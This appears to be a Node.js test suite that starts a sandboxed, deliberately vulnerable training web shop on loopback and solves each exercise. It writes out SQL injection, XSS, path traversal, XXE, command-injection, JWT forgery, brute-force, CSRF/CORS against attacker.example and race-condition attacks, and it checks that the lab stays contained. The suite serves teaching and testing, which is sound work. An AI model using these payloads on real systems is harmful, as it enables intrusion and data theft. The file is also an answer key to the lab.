// Starts the lab on free loopback ports and solves every exercise. Talks to 127.0.0.1 only.
import { test, before, after, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { once } from 'node:events';
import { createHmac, randomBytes } from 'node:crypto';
import { readFileSync, readdirSync } from 'node:fs';
import http from 'node:http';
import https from 'node:https';
import net from 'node:net';

const root = new URL('.', import.meta.url);
let child;
let ports;
let base;
let FLAG;
const tried = new Set();

before(async () => {
  child = spawn(process.execPath, [new URL('server.mjs', root).pathname], { stdio: ['ignore', 'pipe', 'ignore'] });
  const [line] = await once(child.stdout, 'data');
  ports = JSON.parse(line.toString());
  base = `http://127.0.0.1:${ports.http}`;
  const lab = await (await fetch(`${base}/__lab`)).json();
  FLAG = Object.fromEntries(lab.exercises.map((e) => [e.id, e.check.flag]));
});
after(() => child.kill());
beforeEach(() => fetch(`${base}/__reset`, { method: 'POST' }));

/** Raw request, so Host, Origin and odd methods are sent exactly. */
function request(path, { method = 'GET', headers = {}, body, tls = false, agent } = {}) {
  return new Promise((resolve, reject) => {
    const req = (tls ? https : http).request(
      { host: '127.0.0.1', port: tls ? ports.https : ports.http, path, method, headers, agent, rejectUnauthorized: false },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => {
          const buffer = Buffer.concat(chunks);
          resolve({ status: res.statusCode, headers: res.headers, buffer, text: buffer.toString() });
        });
      });
    req.on('error', reject);
    req.end(body);
  });
}
const post = (path, data, headers = {}) => request(path, {
  method: 'POST', body: JSON.stringify(data), headers: { 'Content-Type': 'application/json', ...headers },
});
const cookieOf = (res) => (res.headers['set-cookie'] ?? []).map((c) => c.split(';')[0]).join('; ');
async function alice() {
  const res = await post('/api/login', { username: 'alice', password: 'wonderland' });
  assert.equal(res.status, 200);
  assert.equal(res.headers['x-lab-flag'], undefined);
  return cookieOf(res);
}
function solves(id, res) {
  tried.add(id);
  assert.equal(res.headers['x-lab-flag'], FLAG[id], `${id}: header (status ${res.status}: ${res.text.slice(0, 200)})`);
}
function unsolved(res) {
  assert.equal(res.headers['x-lab-flag'], undefined, res.text.slice(0, 200));
  assert.doesNotMatch(res.text, /FLAG\{/);
}

test('sqli-login', async () => {
  const res = await post('/api/login', { username: "admin'--", password: 'x' });
  solves('sqli-login', res);
  assert.match(res.text, /FLAG\{sqli-login/);
});

test('sqli-union, and SQL is read only', async () => {
  const q = (s) => request(`/products/search?q=${encodeURIComponent(s)}`);
  unsolved(await q('lantern'));
  const res = await q("zzz' UNION SELECT id, label, secret, 0 FROM vault--");
  solves('sqli-union', res);
  assert.ok(res.text.includes(FLAG['sqli-union']));
  assert.match((await q("zzz' UNION SELECT 1, name, sql, 0 FROM sqlite_master--")).text, /CREATE TABLE vault/);
  for (const bad of ["zzz' UNION SELECT 1,2,3,length(randomblob(1000000000))--",
    "zzz' UNION SELECT 1,2,3,load_extension('x')--",
    "zzz' AND (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c) SELECT count(*) FROM c)--"]) {
    assert.match((await q(bad)).text, /SQL error/, bad);
  }
  // Only the first statement is ever compiled.
  await q("'; DROP TABLE products;--");
  await post('/api/login', { username: "'; ATTACH DATABASE '/nonexistent/x' AS x;--", password: '' });
  assert.equal((await (await fetch(`${base}/api/products`)).json()).products.length, 6);
});

test('xss reflected, stored, dom', async () => {
  unsolved(await request('/greet?name=Sam'));
  solves('xss-reflected', await request(`/greet?name=${encodeURIComponent('<script>alert(1)</script>')}`));
  unsolved(await request('/comments'));
  await post('/comments', { author: 'x', text: '<img src=x onerror=alert(1)>' });
  solves('xss-stored', await request('/comments'));
  unsolved(await post('/welcome/report', { url: `${base}/welcome#Sam` }));
  unsolved(await post('/welcome/report', { url: `${base}/welcome#<script>alert(1)</script>` }));
  solves('xss-dom', await post('/welcome/report', { url: `${base}/welcome#<img src=x onerror=alert(1)>` }));
});

test('idor, bfla, method tampering', async () => {
  const cookie = await alice();
  assert.equal((await request('/api/orders/1001')).status, 401);
  unsolved(await request('/api/orders/1002', { headers: { cookie } }));
  solves('idor', await request('/api/orders/1001', { headers: { cookie } }));
  solves('bfla', await request('/admin/users', { headers: { cookie } }));
  unsolved(await request('/admin/maintenance', { headers: { cookie } }));
  unsolved(await request('/admin/maintenance', { method: 'POST', headers: { cookie } }));
  solves('method-tamper', await request('/admin/maintenance', { method: 'PUT', headers: { cookie } }));
});

test('user enumeration, brute force, OTP', async () => {
  const words = async (name) => (await request(`/static/wordlists/${name}.txt`)).text.trim().split('\n');
  let username;
  const lengths = new Set();
  for (const candidate of await words('usernames')) {
    const res = await post('/staff/login', { username: candidate, password: 'nope' });
    lengths.add(res.text.length);
    if (!res.text.includes('No staff account')) {
      solves('user-enum', res);
      username = candidate;
      break;
    }
    unsolved(res);
  }
  assert.equal(username, 'morgan');
  // Every made-up name gives one length and the real one another: sorting by it is enough.
  assert.equal(lengths.size, 2, `lengths ${[...lengths]}`);
  let pending;
  for (const password of await words('passwords')) {
    const res = await post('/staff/login', { username, password });
    if (res.status === 200) {
      solves('brute-force', res);
      pending = cookieOf(res);
      break;
    }
  }
  assert.ok(pending);
  const agent = new http.Agent({ keepAlive: true, maxSockets: 32 });
  let found;
  for (let start = 0; start < 10000 && !found; start += 500) {
    const batch = Array.from({ length: 500 }, (_, i) => request('/staff/otp', {
      agent, method: 'POST', headers: { cookie: pending, 'Content-Type': 'application/x-www-form-urlencoded' },
      body: `code=${String(start + i).padStart(4, '0')}`,
    }));
    found = (await Promise.all(batch)).find((r) => r.status === 200);
  }
  agent.destroy();
  solves('otp', found);
});

test('csrf and cors', async () => {
  const cookie = await alice();
  unsolved(await post('/account/email', { email: 'a@b.test' }, { cookie, origin: base }));
  solves('csrf', await post('/account/email', { email: 'evil@b.test' }, { cookie, origin: 'http://attacker.example' }));
  unsolved(await request('/api/account', { headers: { cookie } }));
  const res = await request('/api/account', { headers: { cookie, origin: 'http://attacker.example' } });
  solves('cors', res);
  assert.equal(res.headers['access-control-allow-origin'], 'http://attacker.example');
  assert.equal(res.headers['access-control-allow-credentials'], 'true');
});

test('open redirect', async () => {
  unsolved(await request('/out?url=/products'));
  const res = await request('/out?url=//attacker.example/x');
  solves('open-redirect', res);
  assert.equal(res.headers.location, '//attacker.example/x');
  const split = await request('/out?url=%0d%0aX-Injected:%201');
  assert.equal(split.headers['x-injected'], undefined);
});

test('traversal stays in the fake tree', async () => {
  const view = (name) => request(`/files/view?name=${encodeURIComponent(name)}`);
  unsolved(await view('manual.txt'));
  solves('traversal', await view('../private/flag.txt'));
  const deep = '../'.repeat(20);
  assert.match((await view(`${deep}etc/passwd`)).text, /^root:x:0:0:root:\/root:\/bin\/sh\nshopd/);
  // Files that exist on the real machine or next to the lab, but not in the fake tree.
  for (const name of [`${deep}etc/os-release`, `${deep}proc/self/environ`, new URL('server.mjs', root).pathname, '../../../../server.mjs']) {
    assert.equal((await view(name)).status, 404, name);
  }
});

test('jwt weak secret and alg none', async () => {
  const cookie = await alice();
  const { token } = JSON.parse((await request('/api/token', { headers: { cookie } })).text);
  const [header, payload, signature] = token.split('.');
  const sign = (secret, data) => createHmac('sha256', secret).update(data).digest('base64url');
  const secrets = (await request('/static/wordlists/secrets.txt')).text.trim().split('\n');
  const secret = secrets.find((s) => sign(s, `${header}.${payload}`) === signature);
  assert.ok(secret);
  const enc = (v) => Buffer.from(JSON.stringify(v)).toString('base64url');
  const admin = enc({ sub: 'alice', role: 'admin' });
  const signed = `${header}.${admin}.${sign(secret, `${header}.${admin}`)}`;
  const none = `${enc({ alg: 'none' })}.${admin}.`;
  const bearer = (path, t) => request(path, { headers: { authorization: `Bearer ${t}` } });
  unsolved(await bearer('/api/jwt/reports', token));
  unsolved(await bearer('/api/jwt/reports', none));
  unsolved(await bearer('/api/jwt/preview', signed));
  solves('jwt-weak', await bearer('/api/jwt/reports', signed));
  solves('jwt-none', await bearer('/api/jwt/preview', none));
});

test('cookie role and mass assignment', async () => {
  const cookie = await alice();
  assert.match(cookie, /acct=cm9sZT11c2Vy/);
  unsolved(await request('/members/lounge', { headers: { cookie } }));
  solves('cookie-role', await request('/members/lounge', { headers: { cookie: `acct=${Buffer.from('role=admin').toString('base64')}` } }));
  unsolved(await post('/api/profile', { display_name: 'Al' }, { cookie }));
  solves('mass-assignment', await post('/api/profile', { credit: 9999 }, { cookie }));
});

test('verbose error and reset token', async () => {
  unsolved(await request('/api/products/1'));
  const err = await request("/api/products/1'");
  solves('verbose-error', err);
  assert.equal(err.status, 500);
  assert.match(err.text, /TypeError/);

  const cookie = await alice();
  await post('/password/forgot', { username: 'alice' });
  const mail = JSON.parse((await request('/mail/inbox', { headers: { cookie } })).text);
  const mine = Number(/token is (\d+)/.exec(mail.messages[0].body)[1]);
  await post('/password/forgot', { username: 'admin' });
  solves('reset-token', await post('/password/reset', { token: String(mine + 1), password: 'owned' }));
});

test('xxe reads only the fake tree', async () => {
  const xml = (target) => `<?xml version="1.0"?><!DOCTYPE s [<!ENTITY x SYSTEM "${target}">]><stock><sku>&x;</sku></stock>`;
  const send = (body) => request('/api/stock/import', { method: 'POST', body, headers: { 'Content-Type': 'application/xml' } });
  solves('xxe', await send(xml('file:///etc/shop/stock.secret')));
  for (const target of ['file:///etc/os-release', 'file:///proc/self/environ', `file://${new URL('server.mjs', root).pathname}`, 'http://127.0.0.1:1/']) {
    assert.equal(JSON.parse((await send(xml(target))).text).imported[0].value, '', target);
  }
});

test('ssrf never opens a socket', async () => {
  const get = (url) => request(`/tools/fetch?url=${encodeURIComponent(url)}`);
  assert.match((await get('http://inventory.internal/status')).text, /metadata\.internal/);
  solves('ssrf', await get('http://metadata.internal/latest/credentials'));
  // A real listener on loopback must not be contacted.
  let connections = 0;
  const canary = net.createServer((s) => { connections += 1; s.destroy(); }).listen(0, '127.0.0.1');
  await once(canary, 'listening');
  const res = await get(`http://127.0.0.1:${canary.address().port}/x`);
  assert.equal(res.status, 502);
  await post('/api/fetch', { url: `http://localhost:${canary.address().port}/` });
  canary.close();
  assert.equal(connections, 0);
  assert.equal((await get('file:///etc/passwd')).status, 502);
});

test('command injection is simulated', async () => {
  const ping = (host) => request(`/tools/ping?host=${encodeURIComponent(host)}`);
  unsolved(await ping('127.0.0.1'));
  solves('cmdi', await ping('127.0.0.1; cat flag.txt'));
  const res = await ping(`x; uname -a && touch /tmp/lab-owned | cat ${new URL('server.mjs', root).pathname}; $(id); constructor`);
  assert.match(res.text, /sh: uname: not found/);
  assert.match(res.text, /sh: touch: not found/);
  assert.match(res.text, /No such file/);
  assert.match(res.text, /sh: constructor: not found/);
});

test('known component: only the advisory that applies works', async () => {
  const plain = await request('/tools/receipt?text=hi');
  unsolved(plain);
  assert.equal(plain.headers['x-powered-by'], 'receipt-press/3.1.0');
  const { components } = JSON.parse((await request('/sbom.json')).text);
  const { advisories } = JSON.parse((await request('/advisories')).text);
  const older = (a, b) => a.localeCompare(b, 'en', { numeric: true }) < 0;
  const open = advisories.filter((a) => older(components.find((c) => c.name === a.component).version, a.fixed));
  assert.deepEqual(open.map((a) => a.component), ['receipt-press']);
  solves('known-component', await request('/tools/receipt?text=hi&layout=debug'));
});

test('negative order', async () => {
  const cookie = await alice();
  const buy = (product, quantity) => post('/checkout', { product, quantity }, { cookie });
  assert.equal((await post('/checkout', { product: 4, quantity: 1 })).status, 401);
  assert.equal((await buy(1, 1)).status, 402);
  const honest = await buy(4, 1);
  unsolved(honest);
  assert.equal(JSON.parse(honest.text).credit, 11);
  for (const bad of ['x', 1.5, 1001, -1001, null]) assert.notEqual((await buy(4, bad)).status, 500, String(bad));
  assert.equal((await buy(99, 1)).status, 400);
  const res = await buy(4, -5);
  solves('negative-order', res);
  assert.equal(JSON.parse(res.text).credit, 56);
  assert.equal((await buy(1, 1)).status, 200);
});

const redeem = (cookie, code = 'LANTERN10') => post('/coupon', { code }, { cookie });
const creditOf = async (cookie) => JSON.parse((await request('/api/profile', { headers: { cookie } })).text).credit;

test('coupon race: five requests at once win, 20 runs out of 20', async () => {
  for (let run = 1; run <= 20; run++) {
    await post('/__reset', {});
    const cookie = await alice();
    const all = await Promise.all(Array.from({ length: 5 }, () => redeem(cookie)));
    const won = all.filter((r) => r.headers['x-lab-flag']);
    assert.ok(won.length >= 1, `run ${run}: ${all.map((r) => r.status)}`);
    for (const res of won) solves('race-coupon', res);
    assert.ok(won[0].text.includes(FLAG['race-coupon']));
    // Whoever came first used the coupon as intended.
    assert.equal(all.filter((r) => r.status === 200).length, won.length + 1, `run ${run}`);
    assert.equal(await creditOf(cookie), 20 + 10 * (won.length + 1), `run ${run}`);
  }
});

test('coupon race: one after another never wins', async () => {
  assert.equal((await post('/coupon', { code: 'LANTERN10' })).status, 401);
  for (let run = 1; run <= 20; run++) {
    await post('/__reset', {});
    const cookie = await alice();
    const wrong = await redeem(cookie, 'nope');
    assert.equal(wrong.status, 400);
    unsolved(wrong);
    const again = await alice();
    const got = [];
    // A second session is the same account.
    for (const c of [cookie, cookie, again, cookie]) got.push(await redeem(c));
    got.forEach(unsolved);
    assert.deepEqual(got.map((r) => r.status), [200, 409, 409, 409], `run ${run}`);
    assert.equal(await creditOf(cookie), 30);
  }
});

test('coupon race: two accounts at once are two honest uses', async () => {
  const bob = cookieOf(await post('/api/login', { username: 'bob', password: 'builder' }));
  const both = await Promise.all([redeem(await alice()), redeem(bob)]);
  both.forEach(unsolved);
  assert.deepEqual(both.map((r) => r.status), [200, 200]);
});

test('a reset puts the coupon back, also while a request is in the gap', async () => {
  const before = await alice();
  assert.equal((await redeem(before)).status, 200);
  assert.equal((await redeem(before)).status, 409);
  await post('/__reset', {});
  const cookie = await alice();
  assert.match((await request('/coupon', { headers: { cookie } })).text, /Your credit: 20</);
  const late = redeem(cookie);
  await new Promise((done) => setTimeout(done, 80));
  await post('/__reset', {});
  // Sent while the old request still waits: the old one must not count as a first use of the new coupon.
  const fresh = await alice();
  const res = await redeem(fresh);
  const old = await late;
  assert.equal(old.status, 409);
  assert.match(old.text, /the lab was reset/);
  unsolved(old);
  assert.equal(res.status, 200);
  unsolved(res);
  assert.equal(await creditOf(fresh), 30);
});

test('log forging', async () => {
  const fail = (username) => request('/login', { method: 'POST', body: `username=${username}&password=x`, headers: { 'Content-Type': 'application/x-www-form-urlencoded' } });
  await alice();
  await fail('someone');
  await fail('two%0alines');
  const honest = await request('/audit/log');
  unsolved(honest);
  assert.match(honest.text, /login ok user=alice\n.* login failed user=someone\n/);
  await fail('x%0a2026-01-01T09:00:00.000Z login ok user=admin');
  const forged = await request('/audit/log');
  solves('log-forging', forged);
  assert.match(forged.text, /^2026-01-01T09:00:00\.000Z login ok user=admin$/m);
});

test('the archive check fails open', async () => {
  for (const pass of ['', '?pass=', '?pass=1234', '?pass=-1']) {
    const res = await request(`/members/archive${pass}`);
    assert.equal(res.status, 403, pass);
    unsolved(res);
  }
  unsolved(await request('/members/archive?pass=4021'));
  solves('fail-open', await request('/members/archive?pass=abc'));
});

test('the course covers all ten topics and every exercise', async () => {
  const { exercises } = JSON.parse((await request('/__lab')).text);
  const ids = Array.from({ length: 10 }, (_, i) => `A${String(i + 1).padStart(2, '0')}`);
  const index = await request('/learn');
  const seen = [];
  const links = new Set();
  for (const id of ids) {
    assert.ok(index.text.includes(`href="/learn/${id}"`), id);
    const res = await request(`/learn/${id}`);
    assert.equal(res.status, 200, id);
    unsolved(res);
    const own = exercises.filter((e) => e.owasp === id);
    assert.ok(own.length > 0, `${id} has no exercise`);
    for (const e of own) {
      assert.ok(res.text.includes(e.title.replace(/'/g, '&#39;')), `${id} lacks ${e.id}`);
      assert.match(e.cwe, /^CWE-\d+$/);
      seen.push(e.id);
    }
    // Markup that was not turned into HTML would show as it is.
    assert.doesNotMatch(res.text.replace(/<pre>[\s\S]*?<\/pre>/g, ''), /\*\*|`|\]\(/, id);
    for (const [, href] of res.text.matchAll(/href="(\/[^"]*)"/g)) links.add(href.replace(/&#38;/g, '&'));
  }
  assert.deepEqual(seen.sort(), Object.keys(FLAG).sort());
  const cookie = await alice();
  for (const href of links) assert.notEqual((await request(href, { headers: { cookie } })).status, 404, href);
  assert.equal((await request('/learn/a03')).headers.location, '/learn/A03');
  assert.equal((await request('/learn/A11')).status, 404);
});

test('progress survives a reset of the data', async () => {
  await request('/members/archive?pass=abc');
  await post('/__reset', {});
  const { solved, total } = JSON.parse((await request('/__progress')).text);
  assert.ok(solved.includes('fail-open'));
  assert.equal(total, Object.keys(FLAG).length);
  assert.match((await request('/learn/A10')).text, /&#10003; Get into the archive/);
});

test('every exercise was solved and flags are distinct', async () => {
  assert.deepEqual([...tried].sort(), Object.keys(FLAG).sort());
  assert.equal(new Set(Object.values(FLAG)).size, Object.keys(FLAG).length);
  const index = await request('/');
  unsolved(index);
  for (const id of Object.keys(FLAG)) assert.ok(index.text.includes(`id="${id}"`), id);
});

test('refuses foreign Host names', async () => {
  for (const host of ['example.com', 'attacker.localhost.example', '127.0.0.1.nip.io', 'localhost.', '10.0.0.1']) {
    for (const tls of [false, true]) {
      assert.equal((await request('/', { headers: { host }, tls })).status, 421, host);
    }
  }
  assert.equal((await request('http://example.com/')).status, 421);
  // No Host at all: only a raw HTTP/1.0 request can say that.
  const bare = net.connect(ports.http, '127.0.0.1');
  bare.end('GET / HTTP/1.0\r\n\r\n');
  const [reply] = await once(bare, 'data');
  assert.match(reply.toString(), /^HTTP\/1\.1 421 /);
  for (const host of ['localhost', `127.0.0.1:${ports.http}`, `[::1]:${ports.http}`]) {
    assert.equal((await request('/', { headers: { host } })).status, 200, host);
  }
  const ws = await request('/ws/chat', { headers: { host: 'example.com', connection: 'Upgrade', upgrade: 'websocket', 'sec-websocket-key': 'x' } });
  assert.equal(ws.status, 421);
});

test('listens on 127.0.0.1 only and has no way to run commands or read files', async () => {
  const listening = readFileSync('/proc/net/tcp', 'utf8').split('\n').map((l) => l.trim().split(/\s+/));
  for (const port of [ports.http, ports.https]) {
    const hex = port.toString(16).toUpperCase().padStart(4, '0');
    assert.deepEqual(listening.filter((f) => f[3] === '0A' && f[1].endsWith(`:${hex}`)).map((f) => f[1]), [`0100007F:${hex}`]);
  }
  const sources = ['server.mjs', ...readdirSync(new URL('lib/', root)).map((f) => `lib/${f}`)];
  const allowed = new Set(['node:http', 'node:https', 'node:crypto', 'node:sqlite', 'node:zlib', 'node:path']);
  for (const file of sources) {
    const text = readFileSync(new URL(file, root), 'utf8');
    for (const [, from] of text.matchAll(/\bfrom '([^']+)'/g)) assert.ok(from.startsWith('.') || allowed.has(from), `${file} imports ${from}`);
    assert.doesNotMatch(text, /\bimport\(|\brequire\(|\beval\(|new Function|process\.binding|getBuiltinModule/, file);
  }
});

test('traffic features', async () => {
  const gz = await request('/api/products', { headers: { 'accept-encoding': 'gzip' }, tls: true });
  assert.equal(gz.headers['content-encoding'], 'gzip');
  assert.equal((await request('/api/catalog/stream')).headers['transfer-encoding'], 'chunked');
  assert.equal((await request('/home')).status, 302);
  assert.equal((await request('/nothing')).status, 404);
  assert.equal((await request('/debug/crash')).status, 500);
  assert.equal((await request('/download/catalog.bin')).buffer.length, 5 * 1024 * 1024);
  assert.equal((await request('/static/hero.png')).buffer.subarray(1, 4).toString(), 'PNG');
  assert.match((await request('/events/ticker?count=1')).text, /^id: 1\ndata: /);
  assert.equal((await request('/shop')).headers['set-cookie'].length, 3);
  const started = Date.now();
  await request('/slow');
  assert.ok(Date.now() - started >= 1900);
  const boundary = 'x' + randomBytes(8).toString('hex');
  const up = await request('/upload', {
    method: 'POST', headers: { 'content-type': `multipart/form-data; boundary=${boundary}` },
    body: `--${boundary}\r\nContent-Disposition: form-data; name="photo"; filename="a.txt"\r\n\r\nhello\r\n--${boundary}--\r\n`,
  });
  assert.equal(JSON.parse(up.text).parts[0].size, 5);
  assert.equal((await request('/upload', { method: 'POST', body: Buffer.alloc(3 * 1024 * 1024) })).status, 413);
});

test('websocket echo over ws and wss', async () => {
  for (const url of [`ws://127.0.0.1:${ports.http}/ws/chat`, `wss://127.0.0.1:${ports.https}/ws/chat`]) {
    if (url.startsWith('wss')) process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';
    const ws = new WebSocket(url);
    const got = [];
    const long = 'y'.repeat(70000);
    await new Promise((resolve, reject) => {
      ws.onerror = () => reject(new Error(`websocket failed: ${url}`));
      ws.onmessage = (e) => {
        got.push(e.data);
        if (got.length === 1) { ws.send('hello'); ws.send(long); }
        if (got.length === 3) resolve();
      };
    });
    ws.close();
    delete process.env.NODE_TLS_REJECT_UNAUTHORIZED;
    assert.deepEqual(got.slice(1), ['hello', long]);
  }
});
